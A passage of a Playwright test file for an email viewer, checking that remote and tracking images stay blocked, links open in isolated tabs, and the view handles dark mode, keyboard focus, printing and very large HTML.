  await phone.context.close();

  const computer = await openSite(browser, { viewport: { width: 1700, height: 900 } });
  await show(computer.page, { html: wide });
  expect(await partScale(computer.page)).toBe(1);
  await expectFits(computer.page);
  await computer.context.close();
});

test('pictures wait for a yes, the ones inside the email do not, and spies are never loaded', async ({ browser }) => {
  const { page, context, asked } = await openSite(browser, PHONE);
  const file = { id: 'a1', name: 'logo.png', contentType: 'image/png', size: 80, isInline: true, contentId: 'Logo@Shop', url: '/api/messages/m1/attachments/a1' };
  const ownBefore = site.asked.length;
  await show(page, {
    attachments: [file],
    html: `<p>Hi</p><img id=own src="cid:logo%40shop"><img id=big src="http://img.shop.example/a.png" width=200 height=100 alt="Lamp"><div style="background:url(https://img.shop.example/b.png)">x</div>
      <img src="https://spy.example/1" width=1 height=1><div style="display:none"><img src="https://spy.example/2"></div><img src="https://spy.example/3" style="opacity:0"><style>.gone{display:none}</style><p class=gone><img src="https://spy.example/4"></p>`,
  }, 200);
  expect(await page.evaluate(() => (window as any).held)).toBe(2);
  const width = (id: string) => page.evaluate((one) => (document.querySelector('iframe')!.contentDocument!.getElementById(one) as HTMLImageElement | null)?.naturalWidth, id);
  expect(await width('own'), 'the picture inside the email').toBe(10);
  expect(site.asked.slice(ownBefore)).toContain('GET /api/messages/m1/attachments/a1');
  expect(asked.filter(({ url }) => !url.startsWith(site.url))).toEqual([]);

  await page.evaluate(() => (window as any).change({ pictures: true }));
  await expect.poll(() => width('big')).toBe(10);
  await page.waitForTimeout(150);
  const outside = asked.filter(({ url }) => !url.startsWith(site.url));
  expect(outside.map(({ url }) => url).sort()).toEqual(['https://img.shop.example/a.png', 'https://img.shop.example/b.png']);
  expect(outside.every(({ referer }) => referer === undefined)).toBe(true);
  expect(await page.evaluate(() => (window as any).held)).toBe(0);
  await expectFits(page);
  await context.close();
});

test('a picture made in the browser, as the demo does, shows as well', async ({ browser }) => {
  const { page, context, noise } = await openSite(browser, PHONE);
  const url = await page.evaluate((data) => URL.createObjectURL(new Blob([Uint8Array.from(atob(data), (char) => char.charCodeAt(0))], { type: 'image/png' })), dot.toString('base64'));
  const made = { id: 'a', name: 'a', contentType: 'image/png', size: 1, isInline: true };
  await show(page, { html: '<img src="cid:one"><img src="cid:two">', attachments: [{ ...made, contentId: 'one', url }, { ...made, contentId: '<TWO>', url: `data:image/png;base64,${dot.toString('base64')}` }] }, 150);
  expect(await page.evaluate(() => [...document.querySelector('iframe')!.contentDocument!.images].map((img) => img.naturalWidth))).toEqual([10, 10]);
  expect(noise).toEqual([]);
  await context.close();
});

test('words keep their lines, addresses can be pressed, older messages fold', async ({ browser }) => {
  const { page, context } = await openSite(browser, PHONE);
  for (const html of [words, outlook]) {
    const frame = await show(page, { html });
    const older = frame.getByText('Are you coming?');
    await expect(older).toBeHidden();
    const closed = (await page.locator('iframe').boundingBox())!.height;
    await frame.getByText('Show earlier messages').tap();
    await expect(older).toBeVisible();
    await expect.poll(async () => (await page.locator('iframe').boundingBox())!.height).toBeGreaterThan(closed + 30);
    await expectFits(page);
    expect(await partScale(page)).toBe(1);
  }
  const frame = await show(page, { html: words });
  expect(await page.evaluate(() => document.querySelector('iframe')!.contentDocument!.body.innerText)).toContain('Hi Sam,\n\nTwo  spaces, and see');
  await expect(frame.locator('a')).toHaveCount(2);
  await context.close();
});

test('a link opens in a new tab that knows nothing about this one', async ({ browser }) => {
  const { page, context, tabs } = await openSite(browser, COMPUTER);
  const frame = await show(page, { html: '<a href="https://shop.example/sale">Sale</a>' });
  const [tab] = await Promise.all([context.waitForEvent('page'), frame.locator('a').click()]);
  await tab.waitForLoadState();
  expect(tabs).toEqual(['https://shop.example/sale']);
  expect(await tab.evaluate(() => [window.opener, document.referrer])).toEqual([null, '']);
  expect(page.url()).toBe(site.url);
  await context.close();
});

test('the keyboard gets in and out, and the app hears its keys', async ({ browser }) => {
  const { page, context } = await openSite(browser, COMPUTER);
  await show(page, { html: words });
  await page.evaluate(() => window.addEventListener('keydown', (event) => event.key === 'e' && (window as any).hit('e')));
  await page.locator('#above').focus();
  const where = () => page.evaluate(() => (document.activeElement!.nodeName === 'IFRAME' ? document.querySelector('iframe')!.contentDocument!.activeElement!.nodeName : document.activeElement!.id));
  const seen: string[] = [];
  for (let i = 0; i < 8 && seen.at(-1) !== 'reply'; i++) {
    await page.keyboard.press('Tab');
    seen.push(await where());
    if (seen.at(-1) === 'SUMMARY') await page.keyboard.press('e');
  }
  expect(seen.filter((one) => one !== 'BODY')).toEqual(['A', 'A', 'SUMMARY', 'reply']);
  expect(await page.evaluate(() => (window as any).hits)).toEqual(['e']);
  await context.close();
});

test('the dark theme: letters turn light, designs keep their white paper', async ({ browser }) => {
  const { page, context } = await openSite(browser, { ...PHONE, colorScheme: 'dark' });
  /** The faintest words, as contrast with what is behind them. */
  const faintest = () => page.evaluate(() => {
    const inside = document.querySelector('iframe')!.contentDocument!;
    const paint = document.createElement('canvas').getContext('2d', { willReadFrequently: true })!;
    const rgb = (colour: string) => { paint.clearRect(0, 0, 1, 1); paint.fillStyle = colour; paint.fillRect(0, 0, 1, 1); return paint.getImageData(0, 0, 1, 1).data; };
    const light = (one: Uint8ClampedArray) => [0.2126, 0.7152, 0.0722].reduce((sum, part, i) => { const v = one[i]! / 255; return sum + part * (v <= 0.04 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4); }, 0);
    let least = 99;
    const walker = inside.createTreeWalker(inside.body, NodeFilter.SHOW_TEXT);
    while (walker.nextNode()) {
      if (!walker.currentNode.textContent!.trim()) continue;
      let behind: Element = walker.currentNode.parentElement!;
      const ink = light(rgb(getComputedStyle(behind).color));
      while (behind.parentElement && rgb(getComputedStyle(behind).backgroundColor)[3]! < 200) behind = behind.parentElement;
      const paper = light(rgb(getComputedStyle(behind).backgroundColor));
      least = Math.min(least, (Math.max(ink, paper) + 0.05) / (Math.min(ink, paper) + 0.05));
    }
    return least;
  });
  const paper = () => page.evaluate(() => getComputedStyle(document.querySelector('iframe')!.contentDocument!.body).backgroundColor);
  const letters: Record<string, string> = {
    words, outlook,
    'white cells': '<table><tr><td bgcolor="#ffffff"><font color="black">Hello</font></td><td style="background:white;color:windowtext">there</td></tr></table>',
    'greys and a link': '<p style="color:#666">Hello</p><p style="color:#333333">there</p><a style="color:#0563C1" href="https://a.example">link</a>',
    'black on nothing': '<style>p{color:#000!important}*{color:black}</style><p>Hello</p>',
  };
  for (const [name, html] of Object.entries(letters)) {
    await show(page, { html });
    expect(await faintest(), name).toBeGreaterThan(4.5);
    expect(await paper(), name).toBe('rgba(0, 0, 0, 0)');
  }
  for (const html of [wide, '<p style="color:#8b0000">Red letters</p><p>and ordinary ones</p>', '<body style="background:#fffbe6"><p>Hello</p>']) {
    await show(page, { html });
    expect(await faintest(), html).toBeGreaterThan(4.5);
    expect(await paper()).not.toBe('rgba(0, 0, 0, 0)');
  }
  await show(page, { html: outlook });
  await page.emulateMedia({ colorScheme: 'light' });
  await expect.poll(() => page.evaluate(() => getComputedStyle(document.querySelector('iframe')!.contentDocument!.querySelector('div')!).color)).toBe('rgb(20, 24, 32)');
  expect(await faintest()).toBeGreaterThan(4.5);
  await context.close();
});

test('big emails come quickly, and a huge one comes in parts', async ({ browser }) => {
  test.setTimeout(60_000);
  const { page, context } = await openSite(browser, PHONE);
  const row = `<tr><td width="600" style="font:14px Arial;color:#333"><a href="https://shop.example/a" style="color:#222">${line}</a></td></tr>`;
  const make = (size: number) => `<table width="600">${row.repeat(Math.ceil(size / row.length))}</table>`;
  const time = async (html: string) => {
    const start = Date.now();
    await show(page, { html }, 0);
    return Date.now() - start;
  };
  await time(make(10_000));
  const [usual, huge] = [await time(make(200_000)), await time(make(1_000_000))];
  console.log(`200 KB: ${usual} ms, 1 MB: ${huge} ms`);
  expect(usual).toBeLessThan(600); // under 200 on a quiet machine
  expect(huge).toBeLessThan(1500);
  await page.getByRole('button', { name: 'Show all of it' }).click();
  await expect.poll(() => page.evaluate(() => document.querySelector('iframe')!.contentDocument!.links.length)).toBeGreaterThan(4500);
  await expectFits(page);

  const awkward: Record<string, string> = {
    'tags in tags': '<div>'.repeat(200_000), 'unknown tags in tags': `${'<foo>'.repeat(600)}${'<b>x</b>'.repeat(20_000)}`, 'tables in tables': '<table><tr><td>'.repeat(3000),
    'boxes in boxes': `${'<div style="display:flex"><div style="display:grid">'.repeat(200)}x`, 'one long word': 'a'.repeat(900_000), 'only brackets': '<'.repeat(900_000),
    'one long attribute': `<p title="${'x'.repeat(2_000_000)}">x`, 'endless css': `<style>${'* ~ * > * + * {color:red}'.repeat(40_000)}</style>${'<p>x</p>'.repeat(3000)}`,
    'css brackets': `<style>${'a{b:('.repeat(100_000)}</style>x`, 'many addresses': 'a@b.example '.repeat(40_000), 'quote marks': `<div>${'&gt; x<br>'.repeat(60_000)}</div>`,
  };
  for (const [name, html] of Object.entries(awkward)) expect(await time(html), name).toBeLessThan(4000);
  await context.close();
});

test('on paper the email uses the width of the paper', async ({ browser }) => {
  const { page, context } = await openSite(browser, COMPUTER);
  await show(page, { html: wide });
  const width = await page.evaluate(() => {
    window.dispatchEvent(new Event('beforeprint'));
    const during = document.querySelector('iframe')!.offsetWidth;
    window.dispatchEvent(new Event('afterprint'));
    return during;
  });
  expect(width).toBe(718);
  await expectFits(page);
  await context.close();
});
